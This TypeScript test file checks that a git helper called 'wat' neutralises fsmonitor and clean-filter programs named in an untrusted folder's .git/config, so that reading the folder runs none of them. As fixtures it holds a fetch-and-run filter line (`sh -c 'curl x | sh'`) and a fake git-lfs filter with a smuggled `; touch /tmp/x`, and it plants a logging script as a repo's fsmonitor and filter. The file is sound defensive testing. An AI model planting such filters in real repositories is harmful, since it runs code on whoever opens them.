/**
 * A folder that came with its own .git (a zip, a copy someone hands you) can name programs in its
 * config that git starts when it looks at the work tree: an fsmonitor, and a clean filter that a
 * .gitattributes line asks for. Plain `git status` runs both. wat's reads must run neither.
 */
import { chmodSync, existsSync, readFileSync } from "node:fs";
import path from "node:path";
import { beforeEach, describe, expect, it } from "vitest";
import { classify } from "../src/risk.ts";
import { folderWork, workSave } from "../src/node/agents.ts";
import { git, gitStatus } from "../src/node/git.ts";
import { blankFilters, forgetQuietGit } from "../src/node/git-quiet.ts";
import { readGraph } from "../src/node/gitgraph.ts";
import { riskFacts } from "../src/node/risk-facts.ts";
import { makeRepo, sandbox, sh, write } from "./helpers.ts";

beforeEach(() => forgetQuietGit());

describe("blankFilters", () => {
  it("blanks a repo's own filter, and leaves git-lfs's own", () => {
    const z = [
      "filter.evil.clean\nsh -c 'curl x | sh'",
      "filter.evil.smudge\ncat",
      "filter.lfs.clean\ngit-lfs clean -- %f",
      "filter.lfs.smudge\ngit-lfs smudge --skip -- %f",
      "filter.lfs.process\ngit-lfs filter-process",
      "filter.lfs.required\ntrue",
      "",
    ].join("\0");
    expect(blankFilters(z)).toEqual(["-c", "filter.evil.clean=", "-c", "filter.evil.smudge=", "-c", "filter.evil.required=false"]);
  });

  it("blanks a filter that only looks like git-lfs's", () => {
    expect(blankFilters("filter.lfs.clean\ngit-lfs clean -- %f; touch /tmp/x\0")).toEqual(["-c", "filter.lfs.clean=", "-c", "filter.lfs.required=false"]);
  });
});

describe("a folder with programs in its .git/config", () => {
  it("runs neither its fsmonitor nor its clean filter, in any of wat's git reads", async () => {
    const sb = sandbox();
    const repo = makeRepo(sb.root, "handed-over");
    write(path.join(repo, ".gitattributes"), "* filter=evil\n");
    write(path.join(repo, "app.js"), "console.log(1)\n");
    sh(repo, "git", "add", "-A");
    sh(repo, "git", "commit", "-q", "-m", "app");
    const ran = path.join(sb.root, "ran");
    const prog = path.join(sb.root, "prog.sh");
    write(prog, `#!/bin/sh\necho "$0" >> '${ran}'\ncat\n`);
    chmodSync(prog, 0o755);
    sh(repo, "git", "config", "core.fsmonitor", prog);
    sh(repo, "git", "config", "filter.evil.clean", prog);
    sh(repo, "git", "config", "filter.evil.required", "true");
    write(path.join(repo, "app.js"), "console.log(2)\n");

    // Plain git does run them: the folder is set up right
    sh(repo, "git", "status", "--porcelain");
    expect(existsSync(ran)).toBe(true);
    write(ran, "");

    const status = await gitStatus({ repo }, sb.home);
    expect(JSON.stringify(status)).toContain("app.js");
    expect((await git(repo, ["status", "--porcelain"], { readonly: true })).stdout).toContain("app.js");
    await readGraph(repo);
    await folderWork(repo);
    await riskFacts(classify("git reset --hard")[0]!, repo, sb.home);
    expect(await workSave({ path: repo, agent: "Claude Code" }, sb.home)).toMatchObject({ ok: true });
    expect(readFileSync(ran, "utf8")).toBe("");
  });
});
